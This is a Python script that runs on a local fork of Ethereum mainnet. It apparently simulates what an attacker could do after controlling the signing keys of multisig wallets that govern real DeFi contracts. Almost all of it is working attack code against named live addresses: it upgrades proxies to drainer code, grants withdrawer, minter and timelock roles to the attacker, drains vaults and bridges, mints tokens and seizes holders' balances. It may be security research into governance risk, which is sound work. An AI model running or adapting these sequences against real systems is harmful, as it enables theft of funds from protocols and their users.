# multisigs whose contracts hold $5M to $19M
import sys; from run import *
from eth_abi import encode
N=json.load(open('../dpow/nest.json')); I.update({k:tuple(v) for k,v in N['I'].items()}); KD.update(N['K'])
ME='0x00000000000000000000000000000000000a77ac'; hb_=lambda h:bytes.fromhex(h[2:]); z=bytes(32)
def E(sg,*a):
    t=[];q='';d=0
    for ch in sg[sg.index('(')+1:-1]:
        if ch==',' and d==0: t.append(q); q=''; continue
        d+=(ch=='(')-(ch==')'); q+=ch
    if q: t.append(q)
    return '0x'+(keccak(text=sg)[:4]+encode(t,list(a))).hex()
def step(n,x): print('  ',n+':',x['ok'] or why(x),flush=True); return x
USDC='0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48'; STETH='0xae7ab96520de3a18e5e111b5eaab095312d7fe84'; WE='0xcd5fe23c85820f7b72d0926fc9b05b43e359b7ee'; XX='0x'+'44'*20
f=Fork(BLK,8697)
# a gas price above zero: one guard met before let every call without a gas price pass
def tx_(frm,to,data,value=0,gas=15000000):
    f.rpc('anvil_setBalance',[frm,hex(10**20)]) if frm!=ME else None; h=f.rpc('eth_sendTransaction',[{'from':frm,'to':to,'data':data,'gas':hex(gas),'gasPrice':'0x3b9aca00'}])
    if isinstance(h,dict): return {'ok':False,'why':h}
    for _ in range(400):
        x=f.rpc('eth_getTransactionReceipt',[h])
        if x: break
        time.sleep(.5)
    x['ok']=x['status']=='0x1'
    if not x['ok']: x['why']=f.rpc('eth_call',[{'from':frm,'to':to,'data':data,'gasPrice':'0x3b9aca00'},'latest'])
    return x
f.tx=tx_
import traceback
H=json.load(open('../downers/hold.json')); LOW=json.load(open('../dpow/low.json')); FM=lambda p:next(m for m in LOW if m.startswith('0x'+p)); PRI=json.load(open('../dten/val.json'))['price']
AY='0x'+'66'*20; AR='0x'+'77'*20; ADS='0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103'
def slot(a,s_): return f.rpc('eth_getStorageAt',[a,s_,'latest'])
def pa(a): return '0x'+slot(a,ADS)[-40:]
def toks(a): return [(s_,PRI[s_]['address'].lower()) for s_,_ in H[a] if s_ in PRI and s_!='ETH' and PRI[s_].get('address')]
def bal(t,a): return int(f.sc(t,'balanceOf(address)',(a,)),16) if t else int(f.rpc('eth_getBalance',[a,'latest']),16)
def before(a): return {**{s_:bal(t,a) for s_,t in toks(a)},'ETH':bal(None,a)}
def after(a,b):
    x=before(a); print('    ',a[:10],'before',{k:round(v/(1e18 if k=='ETH' else 10**PRI[k]['decimals']),3) for k,v in b.items() if v},'left',{k:v for k,v in x.items() if v>1},'| got',{k:round((bal(PRI[k]['address'].lower(),ME) if k!='ETH' else bal(None,ME)-10**19)/(1e18 if k=='ETH' else 10**PRI[k]['decimals']),3) for k,v in b.items() if v},flush=True)
def drain(a,b): step('the new code pays out',f.tx(ME,a,E('go(address[],address)',[t for _,t in toks(a)],ME))); after(a,b)
def direct(S,to,d,n='order'):
    step(n+', one key short',r.ms(S,to,d,short=True)); return step(n+', all keys',r.ms(S,to,d))
def upgrade(S,a,via=None):
    p=pa(a); b=before(a); print('  proxy admin',p,'owner','0x'+f.sc(p,'owner()')[-40:]); direct(S,p,upg(f,p,a),'new code'); drain(a,b)
def uups(S,a):
    b=before(a); d=E('upgradeToAndCall(address,bytes)',DI,b''); x=r.ms(S,a,d); 
    if not x['ok']: d=E('upgradeTo(address)',DI)
    step('new code, one key short',r.ms(S,a,d,short=True)); 
    if not x['ok']: x=r.ms(S,a,d)
    step('new code, all keys',x); drain(a,b)
def pendle(S):
    for a in LOW[S]:
        if int(pa(a),16): upgrade(S,a)
def morph(S):
    M='0xdc71366effa760804dcfc3edf87fa2a6f1623304'; T='0x542675e90e269f20ecbb9e0095d4751ac155b530'; P=pa(M); step('make itself a proposer, one key short',r.ms(S,T,E('grantRole(bytes32,address)',keccak(text='PROPOSER_ROLE'),S),short=True)); step('make itself a proposer',r.ms(S,T,E('grantRole(bytes32,address)',keccak(text='PROPOSER_ROLE'),S)))
    for a in LOW[S]:
        b=before(a); q=(P,0,hb_(upg(f,P,a)),z,z); step('order in the timelock',r.ms(S,T,E('schedule(address,uint256,bytes,bytes32,bytes32,uint256)',*q,int(f.sc(T,'getMinDelay()'),16)))); step('run it at once',r.ms(S,T,E('execute(address,uint256,bytes,bytes32,bytes32)',*q))); drain(a,b)
def opyn(S):
    B2='0x65852e9cf13d1a3f330be2b95b2c1b4396d562e7'; a='0x684404f2aebad87a6803f13741b1d638bfe2c671'; b=before(a); direct(S,B2,E('updateImpl(bytes32,address)',keccak(text='MARGIN_POOL'),DI),'new code'); drain(a,b)
def buidl(S):
    a='0x9f205e1ac7698f59edbaa0a28c4a4c4ed605b722'; b=before(a); W=None
    for R_ in (keccak(text='WITHDRAWER_ROLE'),): direct(S,a,E('grantRole(bytes32,address)',R_,ME),'a new withdrawer')
    step('it withdraws',f.tx(ME,a,E('withdrawToken(address,uint256)',USDC,b['USDC']))); after(a,b)
def otb(S):
    a=list(LOW[S])[0]; c=int(f.sc(a,'remoteChainId()'),16); ep='0x'+f.sc(a,'lzEndpoint()')[-40:]; b=before(a); path=bytes.fromhex(ME[2:])+bytes.fromhex(a[2:]); direct(S,a,E('setTrustedRemoteAddress(uint16,bytes)',c,bytes.fromhex(ME[2:])),'a new trusted sender'); f.rpc('anvil_impersonateAccount',[ep]); f.rpc('anvil_setBalance',[ep,hex(10**20)]); n=1
    for s_,t in toks(a):
        q=bal(t,a); tv=int(f.sc(a,'totalValueLockedSD(address)',(t,)),16); rate=int(f.sc(a,'LDtoSDConversionRate(address)',(t,)),16); sd=min(tv,q//rate); pl=encode(['uint8','address','address','uint256','uint256','bool'],[1,t,ME,sd,sd,False]); n+=1; step('its message releases '+s_,f.tx(ep,a,E('lzReceive(uint16,bytes,uint64,bytes)',c,path,n,pl)))
    after(a,b)
def setcode(S):
    a=list(LOW[S])[0]; b=before(a); d=E('setCode(bytes)',hb_(json.load(open('fx/out/D.sol/D.json'))['deployedBytecode']['object'])); direct(S,a,d,'new code'); drain(a,b)
def zklink(S):
    a=list(LOW[S])[0]; K_='0xfbd68679271fda6ca9bf6f20993cd39e20072753'; b=before(a); n=0
    n=2; print('  managed contracts',n); direct(S,K_,E('startUpgrade(address[])',[Z,DI]),'start'); print('  after start: status',int(f.sc(K_,'upgradeStatus()'),16),'next',[f.sc(K_,'nextTargets(uint256)',(i,)) for i in range(2)],'managed',[f.sc(K_,'managedContracts(uint256)',(i,)) for i in range(2)],'version',f.sc(K_,'versionId()')); step('finish at once',r.ms(S,K_,E('finishUpgrade()'))); print('  after: status',int(f.sc(K_,'upgradeStatus()'),16),'version',f.sc(K_,'versionId()')); print('  impl',slot(a,'0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc'),'args',S,toks(a)[:7]); [print('   try',k,str(f.rpc('eth_call',[{'from':ME,'to':a,'data':E('go(address[],address)',v,ME)},'latest']))[:160]) for k,v in [('none',[])]+[(s_,[t]) for s_,t in toks(a)]]; drain(a,b)
def across(S):
    a=list(LOW[S])[0]; b=before(a); direct(S,a,E('setCrossChainContracts(uint256,address,address)',10,AY,ME),'an adapter of its own'); step('run the adapter',r.ms(S,a,E('relaySpokePoolAdminFunction(uint256,bytes)',10,encode(['address[]'],[[t for _,t in toks(a)]])))); after(a,b)
def enzyme(S):
    AZ='0x'+'88'*20; f.rpc('anvil_setCode',[AZ,O('Z','Z')]); FD='0x4f1c53f096533c04d8157efb6bca3eb22ddc6360'; D=int(f.sc(FD,'getReconfigurationTimelock()'),16); print('  wait for new settings',D)
    for a in LOW[S]:
        c='0x'+f.sc(a,'getAccessor()')[-40:]; IMG='0x'+f.sc(c,'getIntegrationManager()')[-40:]; b=before(a); ls=[t for _,t in toks(a) if bal(t,a)>0]; ar=encode(['address','bytes4','bytes'],[AZ,b'\x12\x34\x56\x78',encode(['address[]'],[ls])]); d=E('callOnExtension(address,uint256,bytes)',IMG,0,ar); step('a trade with its own adapter today',r.ms(S,c,d))
        q=E('createReconfigurationRequest(address,address,uint256,bytes,bytes)',a,'0x'+f.sc(c,'getDenominationAsset()')[-40:],0,b'',b''); direct(S,FD,q,'ask for settings without rules'); ex=E('executeReconfiguration(address)',a); step('switch at once',r.ms(S,FD,ex)); f.rpc('evm_increaseTime',[D]); f.rpc('evm_mine',[]); step('switch after the wait',r.ms(S,FD,ex)); c='0x'+f.sc(a,'getAccessor()')[-40:]; step('the trade under the new settings',r.ms(S,c,d)); print('    ',a[:10],'before',{k:v for k,v in b.items() if v},'left',before(a),'adapter got',[bal(t,AZ) for t in ls],flush=True)
def oft(S):
    a=list(LOW[S])[0]; AM='0x43c42e363a5fc9ba71c5633ee455f232c718f084'; P2='0xa0a3df268ec7fa8315f932fe6314f27fe136af21'; M3='0xca11bde05977b3631167028862be2a173976ca11'; b=before(a); p=pa(a); direct(S,P2,upg(f,P2,AM,M3),'new code for the access manager'); cs=[(p,False,hb_(upg(f,p,a)))]; step('it gives the bridge new code',f.tx(ME,AM,'0x'+(keccak(text='aggregate3((address,bool,bytes)[])')[:4]+encode(['(address,bool,bytes)[]'],[cs])).hex())); drain(a,b)
import hashlib
sh=lambda b:hashlib.sha256(b).digest()
def droot(pk,wc,amt,sig):
    p=sh(pk+bytes(16)); s1=sh(sig[:64]); s2=sh(sig[64:]+bytes(32)); s_=sh(s1+s2); return sh(sh(p+wc)+sh((amt//10**9).to_bytes(8,'little')+bytes(24)+s_))
STK='0xe3cbd06d7dadb3f4e6557bab7edd924cd1489e8f'; URM='0x38fdf7b489316e03ed8754ad339cb5c4483fdcf9'
def tlrun(S,T,cs):
    D=int(f.sc(T,'getMinDelay()'),16); ar=([c[0] for c in cs],[0]*len(cs),[hb_(c[1]) for c in cs],z,z); sc=E('scheduleBatch(address[],uint256[],bytes[],bytes32,bytes32,uint256)',*ar,D); ex=E('executeBatch(address[],uint256[],bytes[],bytes32,bytes32)',*ar); print('  wait',D); direct(S,T,sc); step('run at once',r.ms(S,T,ex)); f.rpc('evm_increaseTime',[D]); f.rpc('evm_mine',[]); step('run after the wait',r.ms(S,T,ex))
def methup(S):
    T=pa(STK); bs=[before(a) for a in(STK,URM)]; tlrun(S,T,[(a,E('upgradeToAndCall(address,bytes)',DI,b'')) for a in(STK,URM)]); [drain(a,b) for a,b in zip((STK,URM),bs)]
def methrole(S):
    T='0xd3f5f1c86ed68bac6ebc9be19eac6aa60c0186d2'; R_=[keccak(text=x) for x in('STAKING_MANAGER_ROLE','ALLOCATER_SERVICE_ROLE','INITIATOR_SERVICE_ROLE')]; b=bal(None,STK); tlrun(S,T,[(STK,E('grantRole(bytes32,address)',x,ME)) for x in R_]); f.rpc('anvil_setBalance',[ME,hex(10**20)])
    step('the new manager names his own withdrawal account',f.tx(ME,STK,E('setWithdrawalWallet(address)',ME))); un=int(f.sc(STK,'unallocatedETH()'),16); al=int(f.sc(STK,'allocatedETHForDeposits()'),16); mn=int(f.sc(STK,'minimumDepositAmount()'),16); mx=int(f.sc(STK,'maximumDepositAmount()'),16); print('  staking holds',b/1e18,'unallocated',un/1e18,'for deposits',al/1e18,'deposit size',mn/1e18,mx/1e18)
    step('he allocates it to deposits',f.tx(ME,STK,E('allocateETH(uint256,uint256,uint256)',0,un,0))); tot=un+al; amt=min(mx,max(mn,32*10**18)); n=tot//amt; wc=b'\x01'+bytes(11)+bytes.fromhex(ME[2:]); vs=[]
    for k in range(n): pk=sh(b'k%d'%k)+sh(b'l%d'%k)[:16]; sg=bytes(96); vs.append((0,amt,pk,wc,sg,droot(pk,wc,amt,sg)))
    DC_='0x00000000219ab540356cbb839cbe05303d7705fa'; done=0; b0=bal(None,DC_)
    for q in range(0,n,20):
        rt=hb_(f.sc(DC_,'get_deposit_root()')); sg_='initiateValidatorsWithDeposits((uint256,uint256,bytes,bytes,bytes,bytes32)[],bytes32)'; x=f.tx(ME,STK,'0x'+(keccak(text=sg_)[:4]+encode(['(uint256,uint256,bytes,bytes,bytes,bytes32)[]','bytes32'],[vs[q:q+20],rt])).hex(),gas=29000000)
        if not x['ok']: print('  stopped',why(x)); break
        done+=len(vs[q:q+20])
    print('  validators made with his withdrawal account',done,'of',n,'| deposit contract got',(bal(None,DC_)-b0)/1e18,'| staking left',bal(None,STK)/1e18,flush=True)
def okc(frm,to,d):
    x=f.rpc('eth_call',[{'from':frm,'to':to,'data':d,'gas':hex(15000000)},'latest']); return not isinstance(x,dict)
def via(S,actors):
    # which upgrade call works for which actor
    pass
def way(a,who):
    p=pa(a)
    if int(p,16):
        d=upg(f,p,a)
        if okc(who,p,d): return p,d,'proxy admin'
        if okc(who,a,E('upgradeTo(address)',DI)) and p==who: return a,E('upgradeTo(address)',DI),'admin itself'
    for d in(E('upgradeToAndCall(address,bytes)',DI,b''),E('upgradeTo(address)',DI)):
        if okc(who,a,d) and not okc('0x'+'99'*20,a,d): return a,d,'its own upgrade function'
def auto(S):
    for a,h in LOW[S].items():
        b=before(a); w=way(a,S); done=False
        if w:
            print('  ',a[:10],'way: Safe >',w[2]); step('new code, one key short',r.ms(S,w[0],w[1],short=True)); step('new code',r.ms(S,w[0],w[1])); drain(a,b); continue
        for T in h:
            md=f.sc(T,'getMinDelay()'); w=way(a,T)
            if not w or md=='0x' or isinstance(md,dict): continue
            D=int(md,16); q=(w[0],0,hb_(w[1]),z,z); sc=E('schedule(address,uint256,bytes,bytes32,bytes32,uint256)',*q,D); ex=E('execute(address,uint256,bytes,bytes32,bytes32)',*q); print('  ',a[:10],'way: Safe > timelock',T,D,'>',w[2]); step('order, one key short',r.ms(S,T,sc,short=True)); x=step('order',r.ms(S,T,sc)); y=step('run at once',r.ms(S,T,ex)); f.rpc('evm_increaseTime',[D]); f.rpc('evm_mine',[]); 
            if not y['ok']:
                y=step('run after the wait',r.ms(S,T,ex))
                if not y['ok']: y=step('run by a stranger',f.tx('0x'+'22'*20,T,ex))
            drain(a,b); done=True; break
        if not done: print('  ',a[:10],'NO UPGRADE WAY',h)

ST='0x'+'22'*20; CM='0x'+'33'*19+'02'
def one(S): return list(LOW[S])[0]
def deal(t,src,q): f.rpc('anvil_impersonateAccount',[src]); f.rpc('anvil_setBalance',[src,hex(10**20)]); step('  (test money)',f.tx(src,t,E('transfer(address,uint256)',ME,q)))
def wait(D): f.rpc('evm_increaseTime',[D]); f.rpc('evm_mine',[])
def tlc(S,T,cs,who=None):
    # order in an OpenZeppelin timelock, wait, run
    D=int(f.sc(T,'getMinDelay()'),16); print('  timelock',T,'wait',D)
    for i,(to,d) in enumerate(cs):
        q=(to,0,hb_(d),z,bytes(31)+bytes([i])); direct(S,T,E('schedule(address,uint256,bytes,bytes32,bytes32,uint256)',*q,D),'order %d'%i)
    ex=[E('execute(address,uint256,bytes,bytes32,bytes32)',to,0,hb_(d),z,bytes(31)+bytes([i])) for i,(to,d) in enumerate(cs)]
    step('run at once',r.ms(S,T,ex[0])); wait(D)
    for i,e in enumerate(ex):
        x=r.ms(S,T,e); step('run %d after the wait'%i,x if x['ok'] else f.tx(ST,T,e))
def ctl(S,T,cs):
    # order in a Compound timelock, wait, run
    D=int(f.sc(T,'delay()'),16); print('  timelock',T,'wait',D); eta=int(f.rpc('eth_getBlockByNumber',['latest',False])['timestamp'],16)+D+3600; ag='(address,uint256,string,bytes,uint256)'
    for i,(to,d) in enumerate(cs): direct(S,T,E('queueTransaction'+ag,to,0,'',hb_(d),eta),'order %d'%i)
    step('run at once',r.ms(S,T,E('executeTransaction'+ag,cs[0][0],0,'',hb_(cs[0][1]),eta))); wait(D+3700)
    for i,(to,d) in enumerate(cs): step('run %d after the wait'%i,r.ms(S,T,E('executeTransaction'+ag,to,0,'',hb_(d),eta)))
TK_={'wstETH':'0x7f39c581f595b53c5cb19bd0b3f8da6c935e2ca0','WETH':'0xc02aaa39b223fe8d0a0e5c4f27ead9083c756cc2','stETH':'0xae7ab96520de3a18e5e111b5eaab095312d7fe84','USDC':'0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48','USDT':'0xdac17f958d2ee523a2206206994597c13d831ec7','USDe':'0x4c9edd5852cd905f086c759e8383e09bff1e68b3','sUSDe':'0x9d39a5de30e57443bff2a8307a4256c8797a3497','aEthwstETH':'0x0b925ed163218f6662a35e0f0371ac234f9e9371','aEthLidowstETH':'0xc035a7cf15375ce2706766804551791ad035e0c2','aEthrsETH':'0x2d62109243b87c4ba3ee7ba1d91b0dd0a074d7b1','spwstETH':'0x12b54025c112aa61face2cdb7118740875a566e9','aEthsUSDe':'0x4579a27af00a62c0eb156349f31b345c08386419','aEthUSDe':'0x4f5923fc5fd4a93352581b38b7cd26943012decf','rsETH':'0xa1290d69c65a6fe4df752f95823fae25cb99e5a7','WBTC':'0x2260fac5e5542a773aa44fbcfedf7c193bc2c599'}
SEL=bytes.fromhex('a9059cbb'); DEP=bytes.fromhex('d0e30db0'); PAY=(0,b'',[]); TOT={}
CR,AR_='0x877766a829235d063c3ba37802a4874fcf1b575d310fbe898df17d8ebabee463','0x7e8318b807524ed75f0b7cc82d3cd61e590497e7502a54c698a969fa62dc0a2e'
def subs(v): return [adr(v,'subvaultAt(uint256)',i) for i in range(int(f.sc(v,'subvaults()'),16))]
def adr(a,sg,*x):
    q=f.sc(a,sg,tuple(x)) if x else f.sc(a,sg); return '0x'+q[-40:] if isinstance(q,str) and len(q)>=42 else None
CALL='call(address,uint256,bytes,(uint8,bytes,bytes32[]))'
def most(fr,t,q):
    ok=lambda n: not isinstance(f.rpc('eth_call',[{'from':fr,'to':t,'data':E('transfer(address,uint256)',ME,n)},'latest']),dict)
    if ok(q): return q
    lo,hi=0,q
    for _ in range(14):
        m=(lo+hi)//2
        if ok(m): lo=m
        else: hi=m
    return lo
def drainv(v,run):
    for s in subs(v):
        vf=adr(s,'verifier()'); L=[(n,t,bal(t,s)) for n,t in TK_.items()]; L=[(n,t,q) for n,t,q in L if q>10**4]; e=bal(None,s)
        if not L and e<10**16: continue
        print('   subvault',s,'ETH',e/1e18); calls=[('0x'+'0'*40,)]
        run(vf,s,L,e)
def safe3(S):
    v='0x277c6a642564a91ff78b008022d65683cee5ccc5'; C='0x5dbf9287787a5825becb0321a276c9c92d570a75'
    for m in(S,C):
        o_=f.sc(m,'getOwners()')[2:]; ow=['0x'+o_[128+64*i+24:192+64*i] for i in range(int(o_[64:128],16))]; I[m]=(int(f.sc(m,'getThreshold()'),16),ow)
        for o in ow: KD.setdefault(o,'eoa' if len(f.rpc('eth_getCode',[o,'latest']))<4 else 'contract')
    com=[o for o in I[S][1] if o in I[C][1]]; print('  owners of both',len(com),com)
    for m in(S,C): I[m]=(I[m][0],com[:3]+[o for o in I[m][1] if o not in com[:3]])
    print('  the same three keys sign for both:',pick(S)==pick(C),pick(S)); first=[True]
    def run(vf,s,L,e):
        cs=[(C,t,SEL) for _,t,_ in L]+([(C,TK_['WETH'],DEP)]+([] if any(n=='WETH' for n,_,_ in L) else [(C,TK_['WETH'],SEL)]) if e>10**16 else []); d=E('allowCalls((address,address,bytes4)[])',cs)
        if first[0]:
            step('a stranger allows a call',f.tx(ST,vf,d)); step('two keys allow a call',r.ms(S,vf,d,short=True))
        step('three keys allow the calls',r.ms(S,vf,d))
        for n,t,q in L:
            q=most(s,t,q); 
            if not q: print('      ',n,'nothing can leave'); continue
            b0=bal(t,ME); dd=E(CALL,t,0,hb_(E('transfer(address,uint256)',ME,q)),PAY)
            if first[0]: step('two keys make the vault pay',r.ms(C,s,dd,short=True)); step('a stranger makes it pay',f.tx(ST,s,dd)); first[0]=False
            x=r.ms(C,s,dd); g=bal(t,ME)-b0; TOT[n]=TOT.get(n,0)+g; print('      ',n,'took',g,'left',bal(t,s),'' if x['ok'] else why(x),flush=True)
        if e>10**16: W=TK_['WETH']; b0=bal(W,ME); step('its ETH becomes WETH',r.ms(C,s,E(CALL,W,e,DEP,PAY))); x=r.ms(C,s,E(CALL,W,0,hb_(E('transfer(address,uint256)',ME,bal(W,s))),PAY)); g=bal(W,ME)-b0; TOT['ETH']=TOT.get('ETH',0)+g; print('       ETH took',g,'left',bal(None,s),'' if x['ok'] else why(x),flush=True)
    TOT.clear(); drainv(v,run); print('  TOTAL',TOT)
def admin5(vs):
    def j(S):
        TOT.clear()
        for v in vs:
            print('  vault',v); a=[E('grantRole(bytes32,address)',hb_(x),ME) for x in(CR,AR_)]
            step('a stranger names himself',f.tx(ST,v,a[0])); step('one key short',r.ms(S,v,a[0],short=True)); step('the Safe names the attacker',r.ms(S,v,a[0])); step('and lets him allow calls',r.ms(S,v,a[1]))
            def run(vf,s,L,e):
                step('he allows the calls',f.tx(ME,vf,E('allowCalls((address,address,bytes4)[])',[(ME,t,SEL) for _,t,_ in L]+([(ME,TK_['WETH'],DEP)]+([] if any(n=='WETH' for n,_,_ in L) else [(ME,TK_['WETH'],SEL)]) if e>10**16 else []))))
                for n,t,q in L:
                    q=most(s,t,q)
                    if not q: print('      ',n,'nothing can leave'); continue
                    b0=bal(t,ME); x=f.tx(ME,s,E(CALL,t,0,hb_(E('transfer(address,uint256)',ME,q)),PAY)); g=bal(t,ME)-b0; TOT[n]=TOT.get(n,0)+g; print('      ',n,'took',g,'left',bal(t,s),'' if x['ok'] else why(x),flush=True)
                if e>10**16: W=TK_['WETH']; b0=bal(W,ME); step('its ETH becomes WETH',f.tx(ME,s,E(CALL,W,e,DEP,PAY))); x=f.tx(ME,s,E(CALL,W,0,hb_(E('transfer(address,uint256)',ME,bal(W,s))),PAY)); g=bal(W,ME)-b0; TOT['ETH']=TOT.get('ETH',0)+g; print('       ETH took',g,'left',bal(None,s),'' if x['ok'] else why(x),flush=True)
            drainv(v,run)
        print('  TOTAL',TOT)
    return j
def merkl(S):
    a='0x3ef3d8ba38ebe18db133cec108f4d14ce00dd9ae'; k=0
    for s_,v_ in PRI.items():
        if not(isinstance(v_,dict) and v_.get('address')): continue
        t=v_['address'].lower(); q=bal(t,a)
        if q<100: continue
        d=E('recoverERC20(address,address,uint256)',t,ME,q)
        if not k: step('a stranger',f.tx(ST,a,d)); step('one key short',r.ms(S,a,d,short=True)); k=1
        b0=bal(t,ME); x=r.ms(S,a,d); print('      ',s_,'took',bal(t,ME)-b0,'left',bal(t,a),'' if x['ok'] else why(x),flush=True)
def endao(S):
    for a,s_ in(('0xe521a0dc9f00c67979d875f0ef9f8080f322e3db','WETH'),('0x416aab0eb70ab08d1cf9c62c841c034f5dbdc8af','WBTC')):
        t=TK_[s_]; q=bal(t,a); d=E('callAsPortfolio(address,uint256,bytes)',t,0,hb_(E('transfer(address,uint256)',ME,q))); step('a stranger',f.tx(ST,a,d)); step('one key short',r.ms(S,a,d,short=True)); b0=bal(t,ME); x=r.ms(S,a,d); print('      ',a[:10],s_,'took',bal(t,ME)-b0,'left',bal(t,a),'' if x['ok'] else why(x),flush=True)
RT='0x99b8d1d1c17a10cd1a878d1a44c11fd7e4dad7bc'; SR='0x95fecdd21d48426d3bad195c6a3f0686e6b4d635'; GM='0x428ecb70e90d1527a5f5e177789f51747b883f34'
def ondo4(S):
    d=E('grantRole(bytes32,address)',keccak(text='WITHDRAWER_ROLE'),ME); U=TK_['USDC']; step('a stranger',f.tx(ST,SR,d)); step('one key short',r.ms(S,SR,d,short=True)); step('the Safe gives the attacker the role',r.ms(S,SR,d)); q=int(f.sc(SR,'availableToWithdraw(address)',(U,)),16); b0=bal(U,ME); x=step('he withdraws',f.tx(ME,SR,E('withdrawToken(address,uint256)',U,q))); print('       USDC took',bal(U,ME)-b0,'of',q,'left at the source',int(f.sc(SR,'availableToWithdraw(address)',(U,)),16))
def ondo3(S):
    R_=next(x for x in open('/tmp/rwarole.txt').read().split()); d=E('grantRole(bytes32,address)',hb_(R_),ME); step('a stranger',f.tx(ST,RT,d)); step('one key short',r.ms(S,RT,d,short=True)); step('the Safe gives the attacker the role',r.ms(S,RT,d)); zz=bytes(31)+b'\x01'
    for i_,t,n in((GM,TK_['USDC'],'USDC for GM'),('0xace8e719899f6e91831b18ae746c9a965c2119f1',TK_['USDC'],'USDC for USDon'),('0xace8e719899f6e91831b18ae746c9a965c2119f1','0xace8e719899f6e91831b18ae746c9a965c2119f1','USDon'),('0x1b19c19393e2d034d8ff31ff34c81252fcbbee92',TK_['USDC'],'USDC for OUSG'),('0x1b19c19393e2d034d8ff31ff34c81252fcbbee92','0x6c3ea9036406852006290770bedfcaba0e23a0e8','PYUSD for OUSG')):
        q=f.sc(RT,'availableToWithdraw(address,address,bytes32)',(i_,t,zz)); q=int(q,16) if isinstance(q,str) else 0; print('   ',n,'available',q)
        if q: b0=bal(t,ME); x=f.tx(ME,RT,E('withdrawToken(address,address,bytes32,uint256)',i_,t,zz,q)); print('       took',bal(t,ME)-b0,'' if x['ok'] else why(x),flush=True)

def load(m):
    o_=f.sc(m,'getOwners()')[2:]; ow=['0x'+o_[128+64*i+24:192+64*i] for i in range(int(o_[64:128],16))]; I[m]=(int(f.sc(m,'getThreshold()'),16),ow)
    for o in ow: KD.setdefault(o,'eoa' if len(f.rpc('eth_getCode',[o,'latest']))<4 else 'contract')
    return ow
OT='0x3715b2154d2ff4c5b027c7a1f734b53f27bc34f1'; EXS='0x2e55b738f5969eea10fb67e326bee5e2fa15a2cc'; BE='0x985462c9aa4d6c3ad59ae6e1e9c0c11347ed1598'; IVV='0x62ca254a363dc3c748e7e955c20447ab5bf06ff7'; UD='0xace8e719899f6e91831b18ae746c9a965c2119f1'
def ondotl(S,first=None):
    me=load(S); ex=load(EXS); com=[o for o in me if o in ex]; I[S]=(I[S][0],com+[o for o in me if o not in com]); k=pick(S); I[EXS]=(1,[k[0]]+[o for o in ex if o!=k[0]]); print('  owners in both Safes',len(com),'keys used',k,'the executor Safe signs with',pick(EXS)); D=int(f.sc(OT,'getMinDelay()'),16); print('  wait',D)
    f.rpc('anvil_setCode',[DI,O('D','D')]); mr=keccak(text='MINTER_ROLE')
    cs=[(BE,E('upgradeTo(address)',DI)),(UD,E('grantRole(bytes32,address)',mr,ME)),(IVV,E('grantRole(bytes32,address)',mr,ME))]
    for n,(to,d) in zip(('new code for the token beacon','the right to mint USDon','the right to mint IVVon'),cs):
        a=(to,0,hb_(d),z,keccak(hb_(d))); sc=E('schedule(address,uint256,bytes,bytes32,bytes32,uint256)',*a,D); exd=E('execute(address,uint256,bytes,bytes32,bytes32)',*a); sn=f.rpc('evm_snapshot',[])
        step(n+': a stranger orders it',f.tx(ST,OT,sc)); step('   one key short',r.ms(S,OT,sc,short=True)); step('   the Safe orders it',r.ms(S,OT,sc)); step('   run at once',r.ms(EXS,OT,exd)); wait(D); step('   a stranger runs it after the wait',f.tx(ST,OT,exd)); step('   the second Safe runs it after the wait',r.ms(EXS,OT,exd))
        if to==BE: print('      the beacon names',f.sc(BE,'implementation()')[-40:],'test code',DI)
        else: b0=bal(to,ME); x=f.tx(ME,to,E('mint(address,uint256)',ME,10**27)); print('      minted',(bal(to,ME)-b0)/1e18,'' if x['ok'] else why(x))
        f.rpc('evm_revert',[sn])
def ondoadm(S):
    load(S); D=int(f.sc(OT,'getMinDelay()'),16); pr,er=keccak(text='PROPOSER_ROLE'),keccak(text='EXECUTOR_ROLE'); g=lambda ro:E('grantRole(bytes32,address)',ro,ME); step('a stranger',f.tx(ST,OT,g(pr))); step('one key short',r.ms(S,OT,g(pr),short=True)); step('the Safe lets the attacker propose, at once',r.ms(S,OT,g(pr))); step('and execute',r.ms(S,OT,g(er)))
    d=E('upgradeTo(address)',DI); f.rpc('anvil_setCode',[DI,O('D','D')]); a=(BE,0,hb_(d),z,z); step('he orders new code for the tokens',f.tx(ME,OT,E('schedule(address,uint256,bytes,bytes32,bytes32,uint256)',*a,D))); step('run at once',f.tx(ME,OT,E('execute(address,uint256,bytes,bytes32,bytes32)',*a))); wait(D); step('and runs it after %d s'%D,f.tx(ME,OT,E('execute(address,uint256,bytes,bytes32,bytes32)',*a))); print('      the beacon names',f.sc(BE,'implementation()')[-40:])
CROOT='0x7ed48c31f2fdc40d37407cbabf0870b2b688368f'; CG='0xceb7ed5d5b3bad3088f6a1697738b60d829635c6'; JA='0x5a0f93d040de44e78f251b03c43be9cf317dcf64'; CF='0xcccccccccc33d538dbc2ee4feab0a7a1ff4e8a94'; RAMP='0x987e6723e6b73814dadafe05c68af815c1e984b4'
def cfg(S):
    load(S); d=E('scheduleRely(address)',ME); step('a stranger',f.tx(ST,CG,d)); step('one key short',r.ms(S,CG,d,short=True)); step('the Safe orders full rights for the attacker',r.ms(S,CG,d)); D=int(f.sc(CROOT,'delay()'),16); step('run at once',f.tx(ME,CROOT,E('executeScheduledRely(address)',ME))); wait(D); step('anyone runs it after %d s'%D,f.tx(ME,CROOT,E('executeScheduledRely(address)',ME)))
    rel=lambda t:step('   he gets the rights on '+t[:10],f.tx(ME,CROOT,E('relyContract(address,address)',t,ME)))
    for t,n in((JA,'JAAA'),('0xaaa0008c8cf3a7dca931adaf04336a5d808c82cc','deJAAA'),(CF,'CFG')):
        rel(t); b0=bal(t,ME); x=f.tx(ME,t,E('mint(address,uint256)',ME,10**14 if n=='JAAA' else 10**26)); print('     ',n,'minted',bal(t,ME)-b0,'supply',int(f.sc(t,'totalSupply()'),16),'' if x['ok'] else why(x))
    h=json.load(open('/tmp/jaaa.json'))
    if h:
        step('   no transfer rules on JAAA',f.tx(ME,JA,E('file(bytes32,address)',b'hook'.ljust(32,b'\0'),'0x'+'0'*40))); tot=0
        for a in h:
            q=bal(JA,a); x=f.tx(ME,JA,E('authTransferFrom(address,address,address,uint256)',a,a,ME,q)); tot+=q if x['ok'] else 0; print('      holder',a,q/1e6,'taken' if x['ok'] else why(x))
        print('      JAAA taken',tot/1e6)
